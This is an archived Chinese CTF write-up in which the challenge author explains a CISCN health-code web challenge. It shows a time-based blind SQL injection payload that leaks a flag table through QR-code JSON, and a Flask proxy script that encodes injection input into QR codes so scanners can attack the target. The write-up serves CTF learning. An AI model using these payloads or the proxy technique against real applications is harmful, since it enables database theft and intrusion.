---
title: CISCN华东南赛区php健康宝wp&思考
author: yikongge
blog_name: 麦窝客
blog_url: https://yikongge.github.io/
source_url: https://yikongge.github.io/2020/09/26/2020-09-23-CINSC-%E5%81%A5%E5%BA%B7%E5%AE%9D
published_at: '2020-09-25'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- Writeup
summary: 链接：https://www.secpulse.com/archives/141956.html
license: 版权归原作者所有
content_hash: sha256:4c7706a0dbd33042161d0429766e01f1f14e8aa2043f5bdcbeedb841e48754ee
---

> **原文标题**：CISCN华东南赛区php健康宝wp&思考
> **作者 / 博客**：yikongge（[麦窝客](https://yikongge.github.io/)）
> **原文链接**：<https://yikongge.github.io/2020/09/26/2020-09-23-CINSC-%E5%81%A5%E5%BA%B7%E5%AE%9D>
> **发布日期**：2020-09-25 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

链接：<https://www.secpulse.com/archives/141956.html>

大家好，我是北京联合大学-小帽，也是本题的出题人。熟悉我的朋友们知道，平时喜欢做做欢乐杂项休闲休闲，所以这次的题目算是个披着web皮的半Misc。
由于微信小程序的开发简单、操作方便等优势，很多的公司、部门都喜欢制作小程序简化工作流程。在红蓝对抗、渗透测试等等场景，可能蓝队的信息中心会遗漏小程序这一边界（有可能是某个部门自己外包做的，信息中心根本不清楚）。而在程序开发过程中，开发者很容易信任某些用户输入，例如直接COPY官方文档中对麦克风、摄像头的操作而忘记了对上传的语音、视频检验。

另：复现可能会上BUUOJ，敬请期待

## writeup

打开题目就看到了熟悉的健康宝，

![image-20200923090851818](./images/01.webp)

先试一下业务，有登录、查健康宝和到访信息登记三个。登录时有提交表单和上传图片，然后在查健康宝的地方可以显示。登录表单看起来没什么破绽；检查html，他并没有想象中的包含，直接给了路径但是文件名被强制改了。

![image-20200923091622174](./images/02.webp)

在防疫登记那里，有一些样例二维码，扫描看到是json（是的，这是彩蛋，留了我校在使用的8个校区）

扫描目录，在/[www.zip得到部分源码（这是个hint，不然留的洞有点太脑洞了](http://www.zip得到部分源码（这是个hint，不然留的洞有点太脑洞了)

在qr.php文件（也就是到放登记）看到用php扫描了刚刚上传的二维码，解json后将其中的id插入进数据库中。这里是没有任何检查的，进行insert注入即可。

![image-20200923094023605](./images/03.webp)

给个payload，剩下的大家自行发挥。

```
1' and (case when (substr((select group_concat(flag) from flag) from 1 for 1 )='f') then sleep(3) else 1 end ),'11');#
```

## 引申

平常遇到sql注入可以双写绕过、大小写绕过这些常见绕过时，直接用sqlmap的插件就可以了。但如果像这个题目一样中间有一些逻辑，就需要自己写脚本或者插件了。

渗透测试时遇到这种较复杂的业务，直接上漏扫工具或sql注入工具就不顶用了。之前听了一个好思路，自己写个转换脚本做工具与靶机之间的agent，把接收的攻击请求转换后再发出去。

抛砖引玉，用这个题目写了一个小demo👇。请求a的内容会转化进二维码转发给靶机

```python
import qrcode
from flask import Flask,request,render_template,session,redirect,url_for
from PIL import Image
import requests
app = Flask(__name__)
url='http://127.0.0.1:807/qr.php'
@app.route('/',methods=['GET'])
def myfunc():
    if request.method=='GET':
        img = qrcode.make('{'+'"id":"{}","name":"1","address":"1","street":"1","phone":"1"'.format(request.args.get("a"))+'}')
        img.save('out.png')
        files={'file':open('out.png','rb')}
        cookies={'PHPSESSID':'ae3ff2f561874eefa103929a9076da9a'}
        req=requests.post(url,files=files,cookies=cookies)
        #req=requests.get(url,params=request.args)
        return req.text
        #return request.args.get("a")
app.run(host='0.0.0.0')
```

用xray扫描<http://10.12.104.60:5000/?a=1> 发现sql注入漏洞

![image-20200923153626377](./images/04.webp)

[赏

奥利给

![](./images/05.webp)

支付宝

![](./images/06.webp)

微信](javascript:;)
